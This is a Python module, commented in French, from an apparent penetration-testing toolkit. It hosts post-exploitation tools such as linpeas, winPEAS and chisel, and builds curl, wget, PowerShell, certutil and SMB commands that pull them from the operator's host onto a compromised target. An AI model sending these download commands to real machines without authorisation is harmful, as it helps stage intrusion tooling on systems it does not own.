"""
Hub de transfert de fichiers par workspace (`files/`).

Permet de déposer des outils/fichiers utiles sur une box (linpeas, winPEAS, pspy,
chisel, ligolo agent…), de les servir via HTTP ou SMB en un clic, et de copier ou
envoyer dans le shell actif la commande de téléchargement adaptée à l'OS cible.
"""

from __future__ import annotations

import re
import uuid
from pathlib import Path

from chocoscan.workspace import file_shown_as, shown_name

MAX_UPLOAD = 64 * 1024 * 1024      # 64 Mo max par fichier déposé
SERVE_TOOLS = ("filehub-http", "filehub-smb", "serve-peas")


def files_dir(ws) -> Path:
    d = ws.dir / "files"
    d.mkdir(parents=True, exist_ok=True)
    return d


def safe_name(name: str) -> str:
    """Nom de fichier sûr (aucune traversée de dossier, ni caractère spécial shell)."""
    raw = re.split(r"[\\/]", str(name or "").strip())[-1].strip()
    clean = re.sub(r"[^A-Za-z0-9._-]", "_", raw).lstrip(".")[:120]
    if not clean:
        raise ValueError("Nom de fichier invalide")
    return clean


def path_in_hub(ws, filename: str) -> Path | None:
    d = (ws.dir / "files").resolve()
    if not d.is_dir():
        return None
    try:
        f = (d / str(filename or "")).resolve()
        if f.parent != d or f.name.startswith("."):
            return None
        return f if f.is_file() else file_shown_as(d, str(filename))
    except (ValueError, OSError):                  # nom trop long, caractère interdit…
        return None


def save_bytes(ws, filename: str, data: bytes) -> Path:
    if len(data) > MAX_UPLOAD:
        raise ValueError(f"Fichier trop lourd ({MAX_UPLOAD // (1024 * 1024)} Mo maximum)")
    name = safe_name(filename)
    d = files_dir(ws)
    target = d / name
    tmp = d / f".upload-{uuid.uuid4().hex[:8]}.tmp"
    tmp.write_bytes(data)
    tmp.replace(target)
    return target


def transfer_commands(filename: str, lhost: str, http_port: int = 8000,
                      smb_share: str = "share") -> dict[str, list[dict]]:
    """Commandes prêtes à copier/envoyer sur la cible pour récupérer `filename`."""
    host = lhost or "LHOST"
    share = re.sub(r"[^A-Za-z0-9_-]", "", str(smb_share or "share")) or "share"
    url = f"http://{host}:{int(http_port)}/{filename}"
    return {
        "linux": [
            {"label": "curl", "cmd": f"curl -fsSL {url} -o /tmp/{filename}"},
            {"label": "wget", "cmd": f"wget -q {url} -O /tmp/{filename}"},
        ],
        "windows": [
            {"label": "PowerShell (iwr)", "cmd": f"iwr -UseBasicParsing -Uri {url} -OutFile $env:TEMP\\{filename}"},
            {"label": "certutil", "cmd": f"certutil -urlcache -split -f {url} %TEMP%\\{filename}"},
            {"label": "SMB copy", "cmd": f"copy \\\\{host}\\{share}\\{filename} %TEMP%\\{filename}"},
        ],
    }


def active_servers(jobs: list[dict]) -> list[dict]:
    """Serveurs HTTP / SMB de transfert actuellement actifs sur ce workspace."""
    out = []
    for j in jobs:
        if j.get("status") == "running" and j.get("tool") in SERVE_TOOLS:
            out.append({
                "id": j.get("id", ""),
                "tool": j.get("tool", ""),
                "tool_name": j.get("tool_name", ""),
                "command": j.get("command", ""),
            })
    return out


def listing(ws, lhost: str = "", http_port: int = 8000, jobs: list[dict] | None = None,
            smb_share: str = "share") -> dict:
    """Liste des fichiers déposés dans `files/`, commandes de transfert et serveurs actifs."""
    d = ws.dir / "files"
    items: list[dict] = []
    if d.is_dir():
        files = [f for f in d.iterdir() if f.is_file() and not f.name.startswith(".")]
        files.sort(key=lambda f: f.stat().st_mtime, reverse=True)
        for f in files:
            items.append({
                "name": shown_name(f.name),
                "size": f.stat().st_size,
                "ts": int(f.stat().st_mtime),
                "commands": transfer_commands(shown_name(f.name), lhost, http_port, smb_share=smb_share),
            })
    return {
        "dir": str(d),
        "lhost": lhost,
        "http_port": int(http_port),
        "smb_share": re.sub(r"[^A-Za-z0-9_-]", "", str(smb_share or "share")) or "share",
        "files": items,
        "servers": active_servers(jobs or []),
    }
